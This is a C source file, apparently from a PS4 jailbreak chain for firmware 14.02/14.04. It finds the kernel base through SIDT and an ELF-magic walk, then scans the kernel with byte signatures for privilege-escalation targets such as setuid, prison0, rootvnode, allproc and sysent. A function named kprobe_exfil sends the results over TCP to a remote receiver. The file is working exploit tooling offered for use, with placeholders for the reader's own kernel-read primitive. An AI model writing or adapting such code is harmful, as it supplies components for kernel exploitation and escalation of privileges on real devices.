// kprobe.c — PS4 userland kernel base + gadget scanner
// target: PS4 fw 14.02 / 14.04, amd64, Orbis (FreeBSD-based)
//
// how it works:
//   1. SIDT instruction reads IDT descriptor (accessible from user ring)
//   2. Walk backwards from IDT base by page until \x7fELF found = kbase
//   3. Parse ELF phdrs to get kernel image size
//   4. Scan kernel .text for byte signatures of known functions
//   5. Resolve RIP-relative operands for pointer gadgets (prison0, rootvnode, allproc, sysent)
//   6. Serialize result + send to receiver via TCP
//
// SMAP note: direct kernel memory reads work when SMAP is off.
// All known PS4 jailbreak chains up to 11.x disable SMAP in the kexploit
// payload. If running pre-kexploit (SMAP potentially on), replace the
// direct dereferences with your chain's kread() primitive once it exists,
// or use the SIDT->ELF-walk path only (kbase is enough to patch offsets).

#include "kprobe.h"
#include <string.h>
#include <stdio.h>

// ----------------------------------------------------------------
// PS4 syscall shim — Orbis uses FreeBSD ABI
// sceNetSocket / sceNetConnect / sceNetSend available from webkit proc
// adjust to however your chain exposes them (usually via sceKernelDlsym)
// ----------------------------------------------------------------
// FILL: wire these to your actual runtime syscall stubs
extern int  _sys_socket(int domain, int type, int proto);
extern int  _sys_connect(int fd, const void *addr, unsigned int len);
extern long _sys_write(int fd, const void *buf, size_t n);
extern int  _sys_close(int fd);

// ----------------------------------------------------------------
// IDT base via SIDT
// ----------------------------------------------------------------
static uint64_t read_idt_base(void) {
    struct {
        uint16_t limit;
        uint64_t base;
    } __attribute__((packed)) idtr = {0, 0};
    __asm__ volatile ("sidt %0" : "=m"(idtr) : : "memory");
    return idtr.base;
}

// ----------------------------------------------------------------
// kbase: walk backwards from IDT base looking for \x7fELF
// each step = one page (4KB)
// max walk = 512 MB (0x20000 pages) — covers all known PS4 kbase ranges
// returns 0 on failure
// ----------------------------------------------------------------
static uint64_t find_kbase(void) {
    uint64_t addr = read_idt_base();
    if (!addr) return 0;

    addr &= ~0xFFFULL; // page-align down

    for (uint32_t i = 0; i < 0x20000; i++, addr -= 0x1000) {
        // guard: kernel VA range on amd64/Orbis starts above 0xFFFF800000000000
        if (addr < 0xFFFF800000000000ULL) return 0;

        // direct read — works with SMAP off
        volatile const uint32_t *p = (volatile const uint32_t *)addr;
        uint32_t magic = *p;
        if (magic == 0x464C457F) // \x7fELF little-endian
            return addr;
    }
    return 0;
}

// ----------------------------------------------------------------
// ELF phdr walk — get size of first PT_LOAD segment
// PS4 kernel ELF is 64-bit, little-endian
// ----------------------------------------------------------------
#define PT_LOAD 1

typedef struct {
    unsigned char e_ident[16];
    uint16_t      e_type;
    uint16_t      e_machine;
    uint32_t      e_version;
    uint64_t      e_entry;
    uint64_t      e_phoff;
    uint64_t      e_shoff;
    uint32_t      e_flags;
    uint16_t      e_ehsize;
    uint16_t      e_phentsize;
    uint16_t      e_phnum;
    uint16_t      e_shentsize;
    uint16_t      e_shnum;
    uint16_t      e_shstrndx;
} Elf64_Ehdr;

typedef struct {
    uint32_t p_type;
    uint32_t p_flags;
    uint64_t p_offset;
    uint64_t p_vaddr;
    uint64_t p_paddr;
    uint64_t p_filesz;
    uint64_t p_memsz;
    uint64_t p_align;
} Elf64_Phdr;

static uint64_t get_kern_size(uint64_t kbase) {
    const Elf64_Ehdr *ehdr = (const Elf64_Ehdr *)kbase;

    // sanity checks
    if (ehdr->e_machine != 0x3E) return 0x2000000; // not x86-64
    if (ehdr->e_phentsize != sizeof(Elf64_Phdr)) return 0x2000000;
    if (ehdr->e_phnum > 32) return 0x2000000;

    uint64_t max_size = 0;
    const Elf64_Phdr *phdr = (const Elf64_Phdr *)(kbase + ehdr->e_phoff);
    for (uint16_t i = 0; i < ehdr->e_phnum; i++) {
        if (phdr[i].p_type == PT_LOAD) {
            uint64_t end = phdr[i].p_offset + phdr[i].p_filesz;
            if (end > max_size) max_size = end;
        }
    }
    return max_size ? max_size : 0x2000000;
}

// ----------------------------------------------------------------
// gadget table
// sigs derived from kernel_1402.bin — replace with real bytes
// mask_at: byte index where a 4-byte RIP-relative displacement lives
//          (wildcard — not compared during match)
// is_rip_rel: 1 = after match, resolve the pointer via RIP+7+disp32
// ----------------------------------------------------------------
typedef struct {
    const char    *name;
    const uint8_t *sig;
    uint8_t        siglen;
    uint8_t        mask_at;    // byte index of 4-byte wildcard window; 0 = none
    uint8_t        is_rip_rel; // 1 = resolve RIP-relative pointer after match
    uint8_t        sig_delta;  // sig starts sig_delta bytes into the function;
                               // subtract from matched VA to get function start
    uint64_t      *out;        // pointer into kprobe_result_t
} gadget_entry_t;

// ----------------------------------------------------------------
// Byte signatures extracted from kernel_1402.bin
//
// copyin:    file_off=0x002b88b0  sig_delta=+0x11  mask_at=10 (LEA rip disp)
// copyout:   file_off=0x002bdc50  sig_delta=+0x00
// setuid:    file_off=0x000c3000  sig_delta=+0x18  mask_at=none (pure register ops)
// prison0:   rip_ref=0x003a36cb   mask_at=3  (ADD rsi,[rip+disp32])
// rootvnode: rip_ref=0x000c6f2f   mask_at=3  (LEA r15,[rip+disp32])
// allproc:   rip_ref=0x000102e7   mask_at=3  (LEA rcx,[rip+disp32])
// sysent:    rip_ref=0x003ff8b5   mask_at=3  (LEA r14,[rip+disp32])
// ----------------------------------------------------------------

// copyin — 14 bytes at func+0x11, skipping MOV RCX,kbase_imm64 at func head
// bytes: 48 83 f9 28 77 49 48 8d 35 FE [disp32] 31
// disp32 at [10..13] zeroed — LEA rsi rip-relative
static const uint8_t SIG_COPYIN[] = {
    0x48, 0x83, 0xf9, 0x28, 0x77, 0x49, 0x48, 0x8d,
    0x35, 0xfe, 0x00, 0x00, 0x00, 0x00
};

// copyout — 14 bytes at func+0x00
// 55 48 89 e5 65 48 8b 04 25 20 00 00 00 4c
// GS-relative read is a stable fingerprint
static const uint8_t SIG_COPYOUT[] = {
    0x55, 0x48, 0x89, 0xe5, 0x65, 0x48, 0x8b, 0x04,
    0x25, 0x20, 0x00, 0x00, 0x00, 0x4c
};

// setuid — 14 bytes at func+0x18, after skipping LEA rbx,[rip+disp] at func+0x11
// 41 89 f5 49 89 fc 83 fe 02 48 8b 03 48 89
// register saves + cmp esi,2 (uid privilege check) — stable
static const uint8_t SIG_SETUID[] = {
    0x41, 0x89, 0xf5, 0x49, 0x89, 0xfc, 0x83, 0xfe,
    0x02, 0x48, 0x8b, 0x03, 0x48, 0x89
};

// prison0 — 14 bytes, displacement at [3..6] zeroed
// instruction: 48 03 35 [disp32] 48 8d 7b 3c ba 40 00
static const uint8_t SIG_PRISON0[] = {
    0x48, 0x03, 0x35, 0x00, 0x00, 0x00, 0x00,
    0x48, 0x8d, 0x7b, 0x3c, 0xba, 0x40, 0x00
};

// rootvnode — 14 bytes, displacement at [3..6] zeroed
// instruction: 4c 8d 3d [disp32] 48 8b 45 d0 49 39 07
static const uint8_t SIG_ROOTVNODE[] = {
    0x4c, 0x8d, 0x3d, 0x00, 0x00, 0x00, 0x00,
    0x48, 0x8b, 0x45, 0xd0, 0x49, 0x39, 0x07
};

// allproc — 14 bytes, displacement at [3..6] zeroed
// instruction: 48 8d 0d [disp32] 48 0f 44 c1 48 8b 18
static const uint8_t SIG_ALLPROC[] = {
    0x48, 0x8d, 0x0d, 0x00, 0x00, 0x00, 0x00,
    0x48, 0x0f, 0x44, 0xc1, 0x48, 0x8b, 0x18
};

// sysent — 14 bytes, displacement at [3..6] zeroed
// instruction: 4c 8d 35 [disp32] 48 c7 c3 80 80 ff ff
static const uint8_t SIG_SYSENT[] = {
    0x4c, 0x8d, 0x35, 0x00, 0x00, 0x00, 0x00,
    0x48, 0xc7, 0xc3, 0x80, 0x80, 0xff, 0xff
};

// ----------------------------------------------------------------
// build gadget table at runtime (needs result struct pointers)
// ----------------------------------------------------------------
static void build_gadget_table(kprobe_result_t *r, gadget_entry_t *tbl) {
    int i = 0;

// G(name, sig, mask_at, is_rip_rel, sig_delta, field)
//   mask_at:   byte offset of 4-byte displacement wildcard; 0 = no wildcard
//   sig_delta: bytes from function start to where this sig begins;
//              scanner subtracts this to report function start VA
#define G(nm, bytes, mask, rip, delta, field) do { \
    tbl[i].name       = (nm);                      \
    tbl[i].sig        = (bytes);                   \
    tbl[i].siglen     = sizeof(bytes);             \
    tbl[i].mask_at    = (mask);                    \
    tbl[i].is_rip_rel = (rip);                     \
    tbl[i].sig_delta  = (delta);                   \
    tbl[i].out        = &r->field;                 \
    i++;                                           \
} while(0)

    //                   mask  rip  delta
    G("copyin",    SIG_COPYIN,    10, 0, 0x11, copyin);
    G("copyout",   SIG_COPYOUT,    0, 0, 0x00, copyout);
    G("setuid",    SIG_SETUID,     0, 0, 0x18, setuid);
    G("prison0",   SIG_PRISON0,    3, 1, 0x00, prison0);
    G("rootvnode", SIG_ROOTVNODE,  3, 1, 0x00, rootvnode);
    G("allproc",   SIG_ALLPROC,    3, 1, 0x00, allproc);
    G("sysent",    SIG_SYSENT,     3, 1, 0x00, sysent);

#undef G
}

#define GADGET_COUNT 7

// ----------------------------------------------------------------
// signature matcher — supports optional 4-byte wildcard window
// ----------------------------------------------------------------
static int sig_match(const uint8_t *buf, const gadget_entry_t *g) {
    for (uint8_t i = 0; i < g->siglen; i++) {
        if (g->mask_at && i >= g->mask_at && i < g->mask_at + 4)
            continue; // wildcard 4-byte window (RIP displacement)
        if (buf[i] != g->sig[i])
            return 0;
    }
    return 1;
}

// ----------------------------------------------------------------
// RIP-relative resolver
// instruction layout assumed:  [prefix+op] [3 bytes] [disp32] [...]
// target_ptr = instr_va + 7 + sign_extend(disp32)
// covers: 48 8D 05 / 48 8B 05 / 48 8D 1D / 48 8D 15 (3-byte opcode prefix)
// ----------------------------------------------------------------
static uint64_t resolve_rip_rel(uint64_t instr_va) {
    int32_t disp;
    // disp32 sits at byte offset 3 in the instruction
    __builtin_memcpy(&disp, (const void *)(instr_va + 3), 4);
    return instr_va + 7 + (int64_t)disp;
}

// ----------------------------------------------------------------
// main scanner
// ----------------------------------------------------------------
static void scan_gadgets(uint64_t kbase, uint64_t kern_size,
                         gadget_entry_t *tbl, int count) {
    const uint8_t *kmap = (const uint8_t *)kbase;
    int remaining = count;

    for (uint64_t off = 0; off + 16 < kern_size && remaining > 0; off += 4) {
        const uint8_t *p = kmap + off;

        for (int gi = 0; gi < count; gi++) {
            gadget_entry_t *g = &tbl[gi];
            if (*g->out) continue;              // already found
            if (p[0] != g->sig[0]) continue;    // fast pre-filter

            if (sig_match(p, g)) {
                uint64_t va = kbase + off;
                if (g->is_rip_rel)
                    *g->out = resolve_rip_rel(va);
                else
                    *g->out = va - g->sig_delta;  // adjust to function start
                remaining--;
            }
        }
    }
}

// ----------------------------------------------------------------
// kprobe_run — main entry point
// ----------------------------------------------------------------
int kprobe_run(kprobe_result_t *out) {
    if (!out) return -1;
    __builtin_memset(out, 0, sizeof(*out));

    // 1. find kernel base
    uint64_t kbase = find_kbase();
    if (!kbase) return -2;
    out->kbase = kbase;

    // 2. get kernel image size from ELF phdrs
    uint64_t kern_size = get_kern_size(kbase);
    out->kern_size = kern_size;

    // 3. build gadget table and scan
    gadget_entry_t tbl[GADGET_COUNT];
    build_gadget_table(out, tbl);
    scan_gadgets(kbase, kern_size, tbl, GADGET_COUNT);

    // 4. set found bitmask
    out->found = 0;
    for (int i = 0; i < GADGET_COUNT; i++) {
        if (*tbl[i].out)
            out->found |= (1 << i);
    }

    return 0;
}

// ----------------------------------------------------------------
// kprobe_serialize — text output for exfil
// ----------------------------------------------------------------
int kprobe_serialize(const kprobe_result_t *r, char *buf, size_t outsz) {
    int pos = 0;

#define EMIT(key, val) \
    pos += snprintf(buf + pos, outsz - pos, key "=0x%llx\n", (unsigned long long)(val))

    EMIT("kbase",     r->kbase);
    EMIT("kern_size", r->kern_size);
    EMIT("copyin",    r->copyin);
    EMIT("copyout",   r->copyout);
    EMIT("setuid",    r->setuid);
    EMIT("prison0",   r->prison0);
    EMIT("rootvnode", r->rootvnode);
    EMIT("allproc",   r->allproc);
    EMIT("sysent",    r->sysent);
    pos += snprintf(buf + pos, outsz - pos, "found_mask=0x%x\n", r->found);

#undef EMIT
    return pos;
}

// ----------------------------------------------------------------
// kprobe_exfil — send result over raw TCP to receiver.py
// uses Orbis sceNet* shims — adjust to your chain's socket API
// ----------------------------------------------------------------

// minimal sockaddr_in for Orbis (matches FreeBSD layout)
struct orbis_sockaddr_in {
    uint8_t  sin_len;
    uint8_t  sin_family;  // AF_INET = 2
    uint16_t sin_port;    // big-endian
    uint32_t sin_addr;    // big-endian
    uint8_t  sin_zero[8];
};

static uint16_t htons_local(uint16_t v) {
    return (uint16_t)((v >> 8) | (v << 8));
}

static uint32_t parse_ipv4(const char *s) {
    // simple "a.b.c.d" parser — no stdlib needed
    uint32_t result = 0;
    int shift = 24;
    uint32_t octet = 0;
    for (; *s; s++) {
        if (*s == '.') {
            result |= (octet & 0xFF) << shift;
            shift -= 8;
            octet = 0;
        } else {
            octet = octet * 10 + (*s - '0');
        }
    }
    result |= (octet & 0xFF) << shift;
    return result;
}

int kprobe_exfil(const char *host, uint16_t port,
                 const char *buf, size_t len) {
    // AF_INET=2, SOCK_STREAM=1, IPPROTO_TCP=6
    int fd = _sys_socket(2, 1, 6);
    if (fd < 0) return -1;

    struct orbis_sockaddr_in addr;
    __builtin_memset(&addr, 0, sizeof(addr));
    addr.sin_len    = sizeof(addr);
    addr.sin_family = 2;
    addr.sin_port   = htons_local(port);
    addr.sin_addr   = __builtin_bswap32(parse_ipv4(host));

    if (_sys_connect(fd, &addr, sizeof(addr)) < 0) {
        _sys_close(fd);
        return -2;
    }

    size_t sent = 0;
    while (sent < len) {
        long n = _sys_write(fd, buf + sent, len - sent);
        if (n <= 0) break;
        sent += (size_t)n;
    }

    _sys_close(fd);
    return (sent == len) ? 0 : -3;
}
